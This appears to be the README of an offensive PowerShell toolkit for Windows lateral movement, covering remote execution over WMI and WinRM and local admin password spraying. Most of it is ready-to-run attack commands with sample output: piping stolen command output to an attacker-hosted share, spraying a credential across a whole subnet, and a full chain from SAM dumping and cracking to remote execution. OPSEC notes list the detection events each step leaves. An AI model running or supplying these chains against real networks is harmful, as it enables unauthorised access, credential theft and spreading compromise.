# lateral/

Remote command execution using Windows-native protocols. No PsExec, no Cobalt Strike, no external tools — WMI and WinRM are built into every Windows install since 2008.

---

## Scripts

### `wmi_exec.ps1` — Remote execution via WMI

**ATT&CK:** T1047 — Windows Management Instrumentation

Spawns a process on a remote host using `Win32_Process.Create()` over WMI. Equivalent to `wmic /node: process call create` but fully PowerShell-native. Supports alternate credentials. WMI exec is fire-and-forget — the remote process is spawned but its output is not returned inline. To capture output, redirect to a UNC share or drop to a local temp file and retrieve it separately.

```powershell
# Run as current user credentials
.\wmi_exec.ps1 -Target 192.168.1.20 -Command "cmd.exe /c whoami > C:\Windows\Temp\out.txt"

# Alternate credentials
.\wmi_exec.ps1 -Target 192.168.1.20 -Command "cmd.exe /c ipconfig" -User CORP\admin -Password "P@ssw0rd"

# Redirect output to attacker-hosted share
.\wmi_exec.ps1 -Target 192.168.1.20 -Command "cmd.exe /c net localgroup Administrators >> \\192.168.1.10\share\out.txt"

# Log execution to file
.\wmi_exec.ps1 -Target 192.168.1.20 -Command "cmd.exe /c systeminfo" -OutFile exec_log.txt
```

**Output:**
```
[*] WMI exec → 192.168.1.20
    Command: cmd.exe /c whoami > C:\Windows\Temp\out.txt
[+] Process spawned. PID: 3412
```

**How it works:**

```powershell
Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList $Command -ComputerName $Target
```

`Win32_Process.Create()` returns immediately with a PID and a return value (0 = success). The spawned process runs in session 0 (SYSTEM context via WMI service), detached from any interactive desktop. Return values are mapped to human-readable errors (access denied, path not found, etc.).

**Retrieving output — patterns:**
```powershell
# 1. Drop to temp file, read back via WMI
.\wmi_exec.ps1 -Target 192.168.1.20 -Command "cmd /c whoami > C:\Windows\Temp\o.txt"
.\wmi_exec.ps1 -Target 192.168.1.20 -Command "cmd /c type C:\Windows\Temp\o.txt >> \\attacker\share\o.txt"

# 2. Chain with winrm_exec.ps1 to retrieve results inline
.\winrm_exec.ps1 -Target 192.168.1.20 -Command "Get-Content C:\Windows\Temp\o.txt"
```

**OPSEC:** Events 4688 (wmic.exe), 4648 (explicit credential logon on initiator), 4624 logon type 3 on target, Sysmon 20 (WMI activity) on target. WMI lateral movement is a well-known EDR detection signal.

---

### `winrm_exec.ps1` — Remote execution via WinRM

**ATT&CK:** T1021.006 — Remote Services: Windows Remote Management

Runs a command on a remote host via `Invoke-Command -ComputerName` and returns the output inline. Unlike WMI, WinRM is interactive — useful for enumeration where you need the output immediately. Supports alternate credentials, custom ports, and HTTPS with self-signed cert bypass.

```powershell
# Run as current user — output returned inline
.\winrm_exec.ps1 -Target 192.168.1.20 -Command "whoami; hostname; ipconfig /all"

# Alternate credentials
.\winrm_exec.ps1 -Target 192.168.1.20 -Command "Get-LocalUser" -User CORP\admin -Password "P@ssw0rd"

# HTTPS (port 5986), skip cert validation
.\winrm_exec.ps1 -Target 192.168.1.20 -Command "Get-Process" -UseSSL -Port 5986

# Save output to file
.\winrm_exec.ps1 -Target 192.168.1.20 -Command "net localgroup Administrators" -OutFile loot.txt
```

**Output:**
```
[*] WinRM exec → 192.168.1.20:5985
    Command: whoami; hostname; ipconfig /all
[+] Output from 192.168.1.20 :
    corp\administrator
    WEB01
    Windows IP Configuration ...
```

**How it works:**

```powershell
Invoke-Command -ComputerName $Target -ScriptBlock { ... } -Credential $cred
```

`Invoke-Command` serializes the scriptblock, transmits it over WS-Management (HTTP/HTTPS), and deserializes the output back. `-SkipCACheck -SkipCNCheck` session options handle self-signed certificates common in internal lab environments without requiring certificate trust setup.

**Prerequisite:** WinRM must be enabled on the target.
```powershell
# On the target (admin required)
winrm quickconfig -q
# Or via GPO: Computer Configuration → Windows Settings → Security Settings → Windows Firewall
```

**Chaining with other toolkit scripts:**
```powershell
# Enumerate then decide pivot target
.\winrm_exec.ps1 -Target 192.168.1.20 -Command ".\priv_check.ps1"

# Run cred_hunt remotely, save results locally
.\winrm_exec.ps1 -Target 192.168.1.20 -Command "Get-Content C:\Windows\Temp\creds.txt" -OutFile loot.txt
```

**OPSEC:** Events 4624 logon type 3 on target, 4688 on target for each spawned process. Microsoft-Windows-WinRM/Operational log records all incoming sessions. WinRM traffic is HTTP (port 5985) or HTTPS (5986) — may be filtered at perimeter but often allowed internally.

---

### `local_admin_spray.ps1` — Local admin credential spray via WMI

**ATT&CK:** T1110.003 — Brute Force: Password Spraying

Tests a single credential against multiple hosts using `Win32_Process.Create()` over WMI. A successful process creation confirms local admin access. Uses RunspacePool for parallel probing. Port 135 is pre-checked before each WMI attempt. Local accounts have no domain lockout policy — each host is tested exactly once.

```powershell
# Spray a subnet
.\local_admin_spray.ps1 -User administrator -Password "Summer2024!" -Subnet 192.168.1.0/24

# From computer list (output of ad_enum.ps1 -Module computers)
.\local_admin_spray.ps1 -User localadmin -Password "P@ssw0rd" -HostFile computers.txt

# Save accessible hosts for follow-on exec
.\local_admin_spray.ps1 -User admin -Password "hash" -HostFile hosts.txt -OutFile access.txt
```

**Output:**
```
[*] Local admin spray: administrator / ************
    Targets : 254 hosts | Threads=20 | Timeout=3000ms

[+] ACCESSIBLE: 192.168.1.10
[+] ACCESSIBLE: 192.168.1.45
[+] ACCESSIBLE: 192.168.1.102

[*] 3 host(s) accessible as administrator.
[*] Next: .\wmi_exec.ps1 -Target <host> -Command '...' -User administrator -Password '...'
```

**How it works:**

Port 135 (RPC endpoint mapper) is probed first via `TcpClient.BeginConnect` to filter unreachable hosts without hanging on WMI timeout. Each test spawns `cmd.exe /c exit` via WMI — a return value of 0 confirms admin access, and the test process is immediately terminated. RunspacePool caps concurrency at `-Threads` (default 20) — same pattern as `tcp_scan.ps1`.

**Full lateral movement chain:**
```powershell
.\ad_enum.ps1 -Module computers -OutFile computers.txt    # 1. Map targets
.\sam_dump.ps1 -Compress -Cleanup                          # 2. Get local creds (on current host)
# crack SAM offline → get local admin hash/password
.\local_admin_spray.ps1 -User administrator -Password "cracked" -HostFile computers.txt -OutFile access.txt
.\wmi_exec.ps1 -Target <accessible_host> -Command "cmd /c whoami" -User administrator -Password "cracked"
```

**OPSEC:** Events 4648 (explicit credential logon, one per host), 4624/4625 on each target (success/failure), 4688 (cmd.exe spawned on accessible targets), Sysmon 20 (WMI activity). Requires port 135 + RPC ephemeral ports (49152+) open between hosts.
